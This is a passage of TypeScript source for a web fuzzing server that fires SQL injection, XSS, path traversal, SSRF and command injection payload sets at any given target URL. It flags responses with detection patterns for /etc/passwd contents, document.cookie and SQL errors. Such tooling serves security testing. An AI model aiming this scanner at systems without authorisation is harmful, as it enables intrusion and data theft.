    /PostgreSQL.*ERROR/i, /Warning.*pg_/i, /valid PostgreSQL result/i,
    /SQLite\/JDBCDriver/i, /System\.Data\.SQLite/i, /SQLiteException/i,
    /SQLSTATE\[/i, /Warning.*mysqli_/i, /Warning.*mysql_/i
  ];
  
  const xssPatterns = [
    /<script[^>]*>.*<\/script>/i,
    /on(error|load|click|mouseover|focus|blur)\s*=/i,
    /javascript\s*:/i,
    /alert\s*\(/i,
    /document\.cookie/i,
    /document\.location/i
  ];
  
  const pathTraversalPatterns = [
    /root:.*:.*:.*:/i,           // /etc/passwd format
    /no such file or directory/i,
    /permission denied/i,
    /cannot find/i,
    /failed to open stream/i,
    /include_path/i,
    /warning.*include/i,
    /require\(.*\).*failed to open/i
  ];
  
  const infoDisclosurePatterns = [
    /stack trace/i, /exception/i, /error in your SQL syntax/i,
    /fatal error/i, /warning\:/i, /notice\:/i,
    /deprecated/i, /strict standards/i,
    /internal server error/i, /application error/i,
    /debug/i, /traceback/i, /stack overflow/i
  ];
  
  const bodyText = result.bodyPreview.toLowerCase();
  
  // Check each pattern type
  if (sqlErrorPatterns.some(p => p.test(bodyText))) {
    reasons.push('Potential SQL error in response');
  }
  
  if (xssPatterns.some(p => p.test(bodyText))) {
    reasons.push('Potential XSS reflection detected');
  }
  
  if (pathTraversalPatterns.some(p => p.test(bodyText))) {
    reasons.push('Possible file disclosure');
  }
  
  if (infoDisclosurePatterns.some(p => p.test(bodyText))) {
    reasons.push('Information disclosure possible');
  }
  
  // Status code based classification
  if ([500, 502, 503, 504].includes(result.statusCode)) {
    reasons.push(`Server error (${result.statusCode})`);
  }
  
  if (result.statusCode === 401 || result.statusCode === 403) {
    reasons.push(`Access control response (${result.statusCode})`);
  }
  
  // Size anomalies (very small or very large responses can be interesting)
  if (result.contentLength > 0 && result.contentLength < 100) {
    reasons.push('Unusually small response');
  }
  
  if (result.contentLength > 100000) {
    reasons.push('Unusually large response');
  }
  
  // Time-based detection
  if (result.responseTime > 5000) {
    reasons.push('Slow response (possible time-based attack)');
  }
  
  // Content-type anomalies
  if (result.contentType && (
    result.contentType.includes('text/plain') ||
    result.contentType.includes('application/json')
  ) && [200, 301, 302].includes(result.statusCode)) {
    // JSON/plain text responses might leak data
  }
  
  // Determine final classification
  if (reasons.length >= 3 || 
      sqlErrorPatterns.some(p => p.test(bodyText)) ||
      xssPatterns.some(p => p.test(bodyText)) ||
      pathTraversalPatterns.some(p => p.test(bodyText))) {
    return { classification: ResponseClassification.VULNERABLE, reason: reasons.join('; ') };
  }
  
  if (reasons.length >= 2 || result.statusCode === 500) {
    return { classification: ResponseClassification.SUSPICIOUS, reason: reasons.join('; ') };
  }
  
  if (reasons.length > 0 || 
      [401, 403, 301, 302, 307].includes(result.statusCode)) {
    return { classification: ResponseClassification.INTERESTING, reason: reasons.join('; ') || 'Notable response characteristics' };
  }
  
  return { classification: ResponseClassification.NORMAL };
}

/**
 * Count words in a string
 * @param text - Text to count words in
 * @returns Word count
 */
function countWords(text: string): number {
  if (!text) return 0;
  return text.split(/\s+/).filter(w => w.length > 0).length;
}

/**
 * Count lines in a string
 * @param text - Text to count lines in
 * @returns Line count
 */
function countLines(text: string): number {
  if (!text) return 0;
  return text.split('\n').length;
}

// ============================================================================
// Main Fuzzer Class
// ============================================================================

/**
 * FuzzEngine - Main class for security fuzzing operations
 * Provides comprehensive fuzzing capabilities with multiple payload types
 */
class FuzzEngine {
  private sessions: Map<string, FuzzSession> = new Map();
  private sessionCounter: number = 0;

  /**
   * Generate a unique session ID
   * @returns Session ID string
   */
  private generateSessionId(): string {
    this.sessionCounter++;
    return `fuzz_${Date.now()}_${this.sessionCounter}_${Math.random().toString(36).substring(2, 8)}`;
  }

  /**
   * Generate a unique result ID
   * @returns Result ID string
   */
  private generateResultId(): string {
    return `res_${Date.now()}_${Math.random().toString(36).substring(2, 12)}`;
  }

  /**
   * Get payloads based on configuration
   * @param config - Fuzz configuration
   * @returns Array of payloads to use
   */
  private getPayloads(config: FuzzConfig): string[] {
    // Custom payloads take precedence
    if (config.customPayloads && config.customPayloads.length > 0) {
      return config.customPayloads;
    }
    
    // Explicit payloads
    if (config.payloads && config.payloads.length > 0) {
      return config.payloads;
    }
    
    // Named payload set
    if (config.payloadSet && PAYLOAD_SETS[config.payloadSet]) {
      return PAYLOAD_SETS[config.payloadSet];
    }
    
    // Default to small set of common payloads
    return [...COMMON_FILENAMES.slice(0, 50), ...NUMBER_PAYLOADS.slice(0, 100)];
  }

  /**
   * Build request URL based on fuzz type and payload
   * @param config - Fuzz configuration
   * @param payload - Current payload value
   * @returns Full URL and any additional options
   */
  private buildRequest(
    config: FuzzConfig,
    payload: string
  ): { url: string; headers: Record<string, string>; body?: string | undefined } {
    let url = config.targetUrl;
    const headers = { ...(config.headers || {}) };
    let body: string | undefined;

    switch (config.fuzzType) {
      case FuzzType.URL_PATH:
        // Replace FUZZ marker or append to path
        if (url.includes('FUZZ')) {
          url = url.replace('FUZZ', encodeURIComponent(payload));
        } else {
          // Append as path segment
          const base = url.replace(/\/+$/, '');
          url = `${base}/${encodeURIComponent(payload)}`;
        }
        break;

      case FuzzType.QUERY_PARAM:
        // Add or replace query parameter
        const paramName = config.position || 'param';
        const urlObj = new URL(url);
        urlObj.searchParams.set(paramName, payload);
        url = urlObj.toString();
        break;

      case FuzzType.POST_DATA:
        // Replace FUZZ in body or use as field value
        if (typeof config.body === 'string') {
          body = config.body.replace('FUZZ', payload);
        } else if (config.body && typeof config.body === 'object') {
          const fieldName = config.position || 'field';
          body = JSON.stringify({ ...config.body, [fieldName]: payload });
        } else {
          const fieldName = config.position || 'field';
          body = `${fieldName}=${encodeURIComponent(payload)}`;
        }
        
        if (!headers['Content-Type']) {
          headers['Content-Type'] = 'application/x-www-form-urlencoded';
        }
        break;

      case FuzzType.HEADER:
        // Set header value
        const headerName = config.position || 'X-Custom-Header';
        headers[headerName] = payload;
        break;

      case FuzzType.JSON_FIELD:
        // Inject into JSON body
        if (typeof config.body === 'string') {
          try {
            const jsonBody = JSON.parse(config.body);
            const fieldName = config.position || 'field';
            jsonBody[fieldName] = payload;
            body = JSON.stringify(jsonBody);
          } catch {
            body = config.body.replace('FUZZ', payload);
          }
        } else {
          const fieldName = config.position || 'field';
          body = JSON.stringify({ ...(config.body as Record<string, unknown>), [fieldName]: payload });
        }
        
        headers['Content-Type'] = 'application/json';
        break;

      case FuzzType.FORM_FIELD:
        // Form data style
        const formField = config.position || 'field';
        body = `${formField}=${encodeURIComponent(payload)}`;
        headers['Content-Type'] = 'application/x-www-form-urlencoded';
        break;
    }

    return { url, headers, body };
  }

  /**
   * Execute a single fuzz request
   * @param config - Fuzz configuration
   * @param payload - Current payload
   * @returns Fuzz result or null if filtered out
   */
  private async executeRequest(
    config: FuzzConfig,
    payload: string
  ): Promise<FuzzResult | null> {
    const startTime = performance.now();
    
    try {
      const { url, headers, body } = this.buildRequest(config, payload);
      
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), config.timeout || 10000);
      
      const requestOptions: RequestInit = {
        method: config.method || (body ? 'POST' : 'GET'),
        headers: {
          'User-Agent': 'FuzzEngine/1.0 (Security Audit Tool)',
          'Accept': '*/*',
          ...headers
        },
        signal: controller.signal,
        redirect: config.followRedirects !== false ? 'follow' : 'manual',
        verbose: false
      };

      if (body && ['POST', 'PUT', 'PATCH'].includes(requestOptions.method || '')) {
        requestOptions.body = body;
      }

      const response = await fetch(url, requestOptions);
      
      clearTimeout(timeoutId);
      
      const endTime = performance.now();
      const responseTime = Math.round(endTime - startTime);
      
      // Get response details
      const statusCode = response.status;
      const contentType = response.headers.get('content-type');
      
      let contentLength = 0;
      const clHeader = response.headers.get('content-length');
      if (clHeader) {
        contentLength = parseInt(clHeader, 10) || 0;
      }
      
      // Get response body (limited preview)
      let bodyPreview = '';
      let wordCount = 0;
      let lineCount = 0;
      
      try {
        const responseText = await response.text();
        bodyPreview = responseText.substring(0, config.bodyPreviewLength || 500);
        wordCount = countWords(bodyPreview);
        lineCount = countLines(bodyPreview);
        
        // Update content length from actual body
        if (contentLength === 0) {
          contentLength = new TextEncoder().encode(responseText).length;
        }
      } catch {
        // Could not read body
        bodyPreview = '';
      }
      
      // Extract all headers
      const responseHeaders: Record<string, string> = {};
      response.headers.forEach((value, key) => {
        responseHeaders[key] = value;
      });
      
      // Get redirect URL
      let redirectUrl: string | null = null;
      if ([301, 302, 303, 307, 308].includes(statusCode)) {
        redirectUrl = response.headers.get('location') || null;
      }
      
      // Build result object
      const result: FuzzResult = {
        id: this.generateResultId(),
        payload,
        payloadType: config.fuzzType,
        url,
        method: requestOptions.method || 'GET',
        statusCode,
        statusText: this.getStatusText(statusCode),
        classification: ResponseClassification.NORMAL,
        contentLength,
        words: wordCount,
        lines: lineCount,
        responseTime,
        contentType,
        headers: responseHeaders,
        redirectUrl,
        bodyPreview,
        timestamp: new Date(),
        matchedFilters: [],
        isInteresting: false
      };
      
      // Apply filters
      if (!this.passesFilters(result, config)) {
        return null;
      }
      
      // Auto-classify if enabled
      if (config.autoClassify !== false) {
        const classification = classifyResponse(result);
        result.classification = classification.classification;
        result.isInteresting = classification.classification !== ResponseClassification.NORMAL;
        if (classification.reason) {
          result.interestReason = classification.reason;
        }
      }
      
      return result;
      
    } catch (error) {
      const endTime = performance.now();
      const responseTime = Math.round(endTime - startTime);
      
      if (error instanceof Error && error.name === 'AbortError') {
        return null; // Timeout
      }
      
      // Return error result for network issues
      return {
        id: this.generateResultId(),
        payload,
        payloadType: config.fuzzType,
        url: config.targetUrl,
        method: config.method || 'GET',
        statusCode: 0,
        statusText: 'Network Error',
        classification: ResponseClassification.ERROR,
        contentLength: 0,
        words: 0,
        lines: 0,
        responseTime,
        contentType: null,
        headers: {},
        redirectUrl: null,
        bodyPreview: error instanceof Error ? error.message : 'Unknown error',
        timestamp: new Date(),
        matchedFilters: [],
        isInteresting: false,
        interestReason: 'Network/request error occurred'
      };
    }
  }

  /**
   * Get standard HTTP status text
   * @param statusCode - HTTP status code
   * @returns Status text
   */
  private getStatusText(statusCode: number): string {
    const texts: Record<number, string> = {
      200: 'OK', 201: 'Created', 204: 'No Content',
      301: 'Moved Permanently', 302: 'Found', 304: 'Not Modified',
      400: 'Bad Request', 401: 'Unauthorized', 403: 'Forbidden',
      404: 'Not Found', 405: 'Method Not Allowed', 429: 'Too Many Requests',
      500: 'Internal Server Error', 502: 'Bad Gateway', 503: 'Service Unavailable',
      504: 'Gateway Timeout'
    };
    return texts[statusCode] || 'Unknown';
  }

  /**
   * Check if result passes configured filters
   * @param result - Fuzz result to check
   * @param config - Configuration with filters
   * @returns True if passes filters
   */
  private passesFilters(result: FuzzResult, config: FuzzConfig): boolean {
    // Status code filters
    if (config.filterStatusCodes?.length && !config.filterStatusCodes.includes(result.statusCode)) {
      return false;
    }
    
    if (config.excludeStatusCodes?.includes(result.statusCode)) {
      return false;
    }
    
    // Size filters
    if (config.filterSize?.min !== undefined && result.contentLength < config.filterSize.min) {
      return false;
    }
    if (config.filterSize?.max !== undefined && result.contentLength > config.filterSize.max) {
      return false;
    }
    
    // Word count filters
    if (config.filterWords?.min !== undefined && result.words < config.filterWords.min) {
      return false;
    }
    if (config.filterWords?.max !== undefined && result.words > config.filterWords.max) {
      return false;
    }
    
    // Line count filters
    if (config.filterLines?.min !== undefined && result.lines < config.filterLines.min) {
      return false;
    }
    if (config.filterLines?.max !== undefined && result.lines > config.filterLines.max) {
      return false;
    }
    
    // Response time filters
    if (config.filterResponseTime?.min !== undefined && result.responseTime < config.filterResponseTime.min) {
      return false;
    }
    if (config.filterResponseTime?.max !== undefined && result.responseTime > config.filterResponseTime.max) {
      return false;
    }
    
    return true;
  }

  /**
   * Calculate session statistics
   * @param results - All results from session
   * @param duration - Session duration in ms
   * @returns Calculated statistics
   */
  calculateStatistics(results: FuzzResult[], duration: number): SessionStatistics {
    const stats: SessionStatistics = {
      totalRequests: results.length,
      successfulRequests: 0,
      failedRequests: 0,
      averageResponseTime: 0,
      minResponseTime: Infinity,
      maxResponseTime: 0,
      averageContentLength: 0,
      byStatusCode: {},
      byClassification: {} as Record<ResponseClassification, number>,
      interestingCount: 0,
      suspiciousCount: 0,
      vulnerableCount: 0,
      duration,
      requestsPerSecond: 0
    };
    
    let totalTime = 0;
    let totalSize = 0;
    
    for (const r of results) {
      // Count by status
      if (r.statusCode >= 200 && r.statusCode < 600) {
        stats.successfulRequests++;
      } else {
        stats.failedRequests++;
      }
      
      // By status code
      stats.byStatusCode[r.statusCode] = (stats.byStatusCode[r.statusCode] || 0) + 1;
      
      // By classification
      stats.byClassification[r.classification] = (stats.byClassification[r.classification] || 0) + 1;
      
      // Interest counts
      if (r.isInteresting) {
        stats.interestingCount++;
      }
      if (r.classification === ResponseClassification.SUSPICIOUS) {
        stats.suspiciousCount++;
      }
      if (r.classification === ResponseClassification.VULNERABLE) {
        stats.vulnerableCount++;
      }
      
      // Timing
      totalTime += r.responseTime;
      stats.minResponseTime = Math.min(stats.minResponseTime, r.responseTime);
      stats.maxResponseTime = Math.max(stats.maxResponseTime, r.responseTime);
      
      // Size
      totalSize += r.contentLength;
    }
    
    // Calculate averages
    stats.averageResponseTime = results.length > 0 ? Math.round(totalTime / results.length) : 0;
    stats.averageContentLength = results.length > 0 ? Math.round(totalSize / results.length) : 0;
    stats.minResponseTime = stats.minResponseTime === Infinity ? 0 : stats.minResponseTime;
    stats.requestsPerSecond = duration > 0 ? Math.round((results.length / duration) * 1000) : 0;
    
    return stats;
  }

  /**
   * Start a new fuzzing session
   * @param config - Fuzz configuration
   * @returns Session with results
   */
  async startFuzzing(config: FuzzConfig): Promise<FuzzSession> {
    const sessionId = this.generateSessionId();
    const payloads = this.getPayloads(config);
    
    // Initialize session
    const session: FuzzSession = {
      id: sessionId,
      config,
      status: 'running',
      startTime: new Date(),
      totalPayloads: payloads.length,
      completedPayloads: 0,
      results: [],
      errors: [],
      statistics: {
        totalRequests: 0,
        successfulRequests: 0,
        failedRequests: 0,
        averageResponseTime: 0,
        minResponseTime: 0,
        maxResponseTime: 0,
        averageContentLength: 0,
        byStatusCode: {},
        byClassification: {} as Record<ResponseClassification, number>,
        interestingCount: 0,
        suspiciousCount: 0,
        vulnerableCount: 0,
        duration: 0,
        requestsPerSecond: 0
      }
    };
    
    this.sessions.set(sessionId, session);
    
    try {
      const concurrency = config.concurrency || 10;
      const delay = config.delay || 0;
      
      // Process payloads in batches
      for (let i = 0; i < payloads.length; i += concurrency) {
        // Check if stopped
        if (session.status === 'stopped') {
          break;
        }
        
        const batch = payloads.slice(i, i + concurrency);
        
        // Apply delay between batches if configured
        if (delay > 0 && i > 0) {
          await new Promise(resolve => setTimeout(resolve, delay));
        }
        
        // Execute batch concurrently
        const batchResults = await Promise.allSettled(
          batch.map(payload => this.executeRequest(config, payload))
        );
        
        // Process results
        for (const batchResult of batchResults) {
          session.completedPayloads++;
          
          if (batchResult.status === 'fulfilled' && batchResult.value !== null) {
            session.results.push(batchResult.value);
          } else if (batchResult.status === 'rejected') {
            session.errors.push(batchResult.reason?.message || 'Unknown error');
          }
        }
        
        // Update statistics periodically
        session.statistics = this.calculateStatistics(
          session.results,
          Date.now() - session.startTime.getTime()
        );
      }
      
      session.status = 'completed';
      session.endTime = new Date();
      session.statistics.duration = session.endTime.getTime() - session.startTime.getTime();
      session.statistics.requestsPerSecond = 
        session.statistics.duration > 0 
          ? Math.round((session.results.length / session.statistics.duration) * 1000)
          : 0;
      
    } catch (error) {
      session.status = 'error';
      session.errors.push(error instanceof Error ? error.message : 'Unknown error');
      session.endTime = new Date();
    }
    
    return session;
  }

  /**
   * Stop an active session
   * @param sessionId - Session to stop
   * @returns True if stopped
   */
  stopSession(sessionId: string): boolean {
    const session = this.sessions.get(sessionId);
    if (session && session.status === 'running') {
      session.status = 'stopped';
      return true;
    }
    return false;
  }

  /**
   * Get session by ID
   * @param sessionId - Session ID
   * @returns Session or null
   */
  getSession(sessionId: string): FuzzSession | null {
    return this.sessions.get(sessionId) || null;
  }

  /**
   * List all sessions (summaries)
   * @returns Array of session summaries
   */
  listSessions(): SessionSummary[] {
    const summaries: SessionSummary[] = [];
    
    for (const [, session] of this.sessions) {
      summaries.push({
        id: session.id,
        targetUrl: session.config.targetUrl,
        fuzzType: session.config.fuzzType,
        status: session.status,
        totalPayloads: session.totalPayloads,
        findings: session.results.filter(r => r.isInteresting).length,
        duration: session.endTime 
          ? session.endTime.getTime() - session.startTime.getTime()
          : Date.now() - session.startTime.getTime(),
        createdAt: session.startTime
      });
    }
    
    // Sort by creation date descending
    summaries.sort((a, b) => b.createdAt.getTime() - a.createdAt.getTime());
    
    return summaries;
  }

  /**
   * Get dashboard statistics
   * @returns Dashboard stats
   */
  getDashboardStats(): DashboardStats {
    const now = Date.now();
    let activeSessions = 0;
    let totalRequests = 0;
    let totalFindings = 0;
    let totalRps = 0;
    
    for (const [, session] of this.sessions) {
      if (session.status === 'running') {
        activeSessions++;
      }
      totalRequests += session.results.length;
      totalFindings += session.results.filter(r => r.isInteresting).length;
      totalRps += session.statistics.requestsPerSecond;
    }
    
    return {
      activeSessions,
      totalSessions: this.sessions.size,
      totalRequests,
      totalFindings,
      averageRps: this.sessions.size > 0 ? Math.round(totalRps / this.sessions.size) : 0,
      uptime: process.uptime(),
      recentSessions: this.listSessions().slice(0, 10)
    };
  }

  /**
   * Get available payload sets
   * @returns Payload set names and sizes
   */
  getAvailablePayloadSets(): Record<string, { name: string; size: number; description: string }> {
    const descriptions: Record<string, string> = {
      path_traversal: 'Path traversal and LFI payloads',
      sql_injection: 'SQL injection test payloads',
      xss: 'Cross-site scripting payloads',
      command_injection: 'OS command injection payloads',
      common_files: 'Common filename dictionary',
      numbers: 'Numeric sequence (1-1000)',
      characters: 'Special characters and encodings',
      fuzzdb_paths: 'FuzzDB-inspired path names',
      fuzzdb_params: 'FuzzDB-inspired parameter names',
      lfi: 'Local file inclusion payloads',
      ssrf: 'Server-side request forgery payloads',
      open_redirect: 'Open redirect payloads',
      ssti: 'Server-side template injection payloads',
      user_agents: 'User-Agent strings for header fuzzing',
      headers: 'HTTP header values for testing',
      all: 'Combined selection of key payloads'
    };
    
    const result: Record<string, { name: string; size: number; description: string }> = {};
    
    for (const [key, payloads] of Object.entries(PAYLOAD_SETS)) {
      result[key] = {
        name: key,
        size: payloads.length,
        description: descriptions[key] || 'Custom payload set'
      };
    }
    
    return result;
  }
}

// ============================================================================
// HTTP Server Setup
// ============================================================================

// Create global FuzzEngine instance
const fuzzEngine = new FuzzEngine();

/**
 * Handle CORS headers
 * @param response - Response to modify
 * @returns Response with CORS headers
 */
function addCorsHeaders(response: Response): Response {
  const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type, Authorization',
    'Access-Control-Max-Age': '86400'
  };
  
  return new Response(response.body, {
    status: response.status,
    headers: { ...response.headers, ...corsHeaders }
  });
}

/**
 * Create standardized JSON response
 * @param success - Operation success
 * @param data - Response data
 * @param statusCode - HTTP status code
 * @param error - Optional error message
 * @returns Response object
 */
function createJsonResponse(success: boolean, data: unknown, statusCode = 200, error?: string): Response {
  const body: Record<string, unknown> = { success, data };
  if (error) body.error = error;
  
  return addCorsHeaders(new Response(JSON.stringify(body), {
    status: statusCode,
    headers: { 'Content-Type': 'application/json' }
  }));
}

/**
 * Parse JSON body from request
 * @param request - Request to parse
 * @returns Parsed object or null
 */
async function parseBody<T>(request: Request): Promise<T | null> {
  try {
    const text = await request.text();
    return text ? JSON.parse(text) : null;
  } catch {
    return null;
  }
}

// Start server
const server = serve({
  port: 3031,
  async fetch(request: Request): Promise<Response> {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method;
    
    // CORS preflight
    if (method === 'OPTIONS') {
      return addCorsHeaders(new Response(null, { status: 204 }));
    }
    
    try {
      // Health check
      if (path === '/health' && method === 'GET') {
        return createJsonResponse(true, {
          service: 'Fuzzing Engine',
          version: '1.0.0',
          status: 'healthy',
          uptime: process.uptime(),
          activeSessions: fuzzEngine['sessions'].size
        });
      }
      
      // Get available payload sets
      if (path === '/api/payload-sets' && method === 'GET') {
        return createJsonResponse(true, fuzzEngine.getAvailablePayloadSets());
      }
      
      // Start fuzzing session
      if (path === '/api/fuzz' && method === 'POST') {
        const config = await parseBody<FuzzConfig>(request);
        
        if (!config?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        if (!config.fuzzType) {
          return createJsonResponse(false, null, 400, 'Missing required field: fuzzType');
        }
        
        // Validate fuzz type
        const validTypes = Object.values(FuzzType);
        if (!validTypes.includes(config.fuzzType)) {
          return createJsonResponse(false, null, 400, 
            `Invalid fuzzType. Must be one of: ${validTypes.join(', ')}`);
        }
        
        // Validate target URL
        try {
          new URL(config.targetUrl);
        } catch {
          return createJsonResponse(false, null, 400, 'Invalid targetUrl format');
        }
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          completedPayloads: session.completedPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics,
          errors: session.errors.length > 0 ? session.errors : undefined
        });
      }
      
      // Quick URL path fuzz
      if (path === '/api/quick-fuzz' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; payloadSet?: PayloadSetName }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.URL_PATH,
          payloadSet: body.payloadSet || 'fuzzdb_paths',
          concurrency: 15,
          timeout: 8000,
          autoClassify: true,
          showBodyPreview: true,
          bodyPreviewLength: 300
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // SQL Injection fuzz
      if (path === '/api/fuzz/sql' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; position?: string }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.QUERY_PARAM,
          payloadSet: 'sql_injection',
          position: body.position || 'id',
          concurrency: 5,
          timeout: 10000,
          autoClassify: true,
          filterStatusCodes: [200, 500, 502, 503]
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // XSS fuzz
      if (path === '/api/fuzz/xss' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; position?: string }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.QUERY_PARAM,
          payloadSet: 'xss',
          position: body.position || 'q',
          concurrency: 10,
          timeout: 8000,
          autoClassify: true,
          filterStatusCodes: [200, 301, 302]
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // Path traversal / LFI fuzz
      if (path === '/api/fuzz/path-traversal' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; position?: string }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.QUERY_PARAM,
          payloadSet: 'lfi',
          position: body.position || 'file',
          concurrency: 10,
          timeout: 8000,
          autoClassify: true,
          filterStatusCodes: [200, 301, 302, 500]
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // SSRF fuzz
      if (path === '/api/fuzz/ssrf' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; position?: string }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.QUERY_PARAM,
          payloadSet: 'ssrf',
          position: body.position || 'url',
          concurrency: 10,
          timeout: 10000,
          autoClassify: true,
          filterStatusCodes: [200, 301, 302, 400, 401, 403, 500]
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // Command injection fuzz
      if (path === '/api/fuzz/command' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; position?: string }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.QUERY_PARAM,
          payloadSet: 'command_injection',
          position: body.position || 'cmd',
          concurrency: 5,
          timeout: 15000,
          delay: 100,
          autoClassify: true,
          filterStatusCodes: [200, 500, 502, 504]
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // Header fuzzing
      if (path === '/api/fuzz/header' && method === 'POST') {
        const body = await parseBody<{ targetUrl: string; headerName?: string }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.HEADER,
          payloadSet: 'headers',
          position: body.headerName || 'X-Custom-Header',
          concurrency: 10,
          timeout: 8000,
          autoClassify: true
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // POST data fuzzing
      if (path === '/api/fuzz/post' && method === 'POST') {
        const body = await parseBody<{ 
          targetUrl: string; 
          fieldName?: string;
          payloadSet?: PayloadSetName;
        }>(request);
        
        if (!body?.targetUrl) {
          return createJsonResponse(false, null, 400, 'Missing required field: targetUrl');
        }
        
        const config: FuzzConfig = {
          targetUrl: body.targetUrl,
          fuzzType: FuzzType.POST_DATA,
          payloadSet: body.payloadSet || 'fuzzdb_params',
          position: body.fieldName || 'field',
          concurrency: 10,
          timeout: 8000,
          autoClassify: true
        };
        
        const session = await fuzzEngine.startFuzzing(config);
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          totalPayloads: session.totalPayloads,
          findings: session.results.filter(r => r.isInteresting).length,
          results: session.results,
          statistics: session.statistics
        });
      }
      
      // Get session status/results
      if (path === '/api/session' && method === 'GET') {
        const sessionId = url.searchParams.get('sessionId');
        
        if (!sessionId) {
          return createJsonResponse(false, null, 400, 'Missing query parameter: sessionId');
        }
        
        const session = fuzzEngine.getSession(sessionId);
        
        if (!session) {
          return createJsonResponse(false, null, 404, 'Session not found');
        }
        
        return createJsonResponse(true, {
          sessionId: session.id,
          status: session.status,
          config: session.config,
          totalPayloads: session.totalPayloads,
          completedPayloads: session.completedPayloads,
          results: session.results,
          statistics: session.statistics,
          errors: session.errors.length > 0 ? session.errors : undefined
        });
      }
      
      // List all sessions
      if (path === '/api/sessions' && method === 'GET') {
        return createJsonResponse(true, fuzzEngine.listSessions());
      }
      
      // Stop session
      if (path === '/api/session/stop' && method === 'POST') {
        const body = await parseBody<{ sessionId: string }>(request);
        
        if (!body?.sessionId) {
          return createJsonResponse(false, null, 400, 'Missing required field: sessionId');
        }
        
        const stopped = fuzzEngine.stopSession(body.sessionId);
        
        if (stopped) {
          return createJsonResponse(true, { message: 'Session stopped successfully' });
        }
        
        return createJsonResponse(false, null, 404, 'Session not found or not running');
      }
      
      // Dashboard endpoint
      if (path === '/api/dashboard' && method === 'GET') {
        return createJsonResponse(true, fuzzEngine.getDashboardStats());
      }
      
      // 404 for unknown routes
      return createJsonResponse(false, null, 404, 'Endpoint not found');
      
    } catch (error) {
      console.error('Server error:', error);
      return createJsonResponse(
        false,
        null,
        500,
        error instanceof Error ? error.message : 'Internal server error'
      );
    }
  }
});

console.log(`
╔═══════════════════════════════════════════════════════════╗
║              Professional Fuzzing Engine                   ║
║             (WFuzz / FFUF / Burp Intruder)                 ║
╠═══════════════════════════════════════════════════════════╣
║  Server running on: http://localhost:3031                  ║
║                                                          ║
║  Endpoints:                                              ║
║  GET  /health              - Health check                ║
║  GET  /api/payload-sets    - Available payload sets      ║
║  POST /api/fuzz            - Custom fuzzing session      ║
║  POST /api/quick-fuzz      - Quick URL path fuzz         ║
║  POST /api/fuzz/sql        - SQL Injection fuzz          ║
║  POST /api/fuzz/xss        - XSS fuzz                    ║
║  POST /api/fuzz/path-trav  - Path Traversal/LFI fuzz     ║
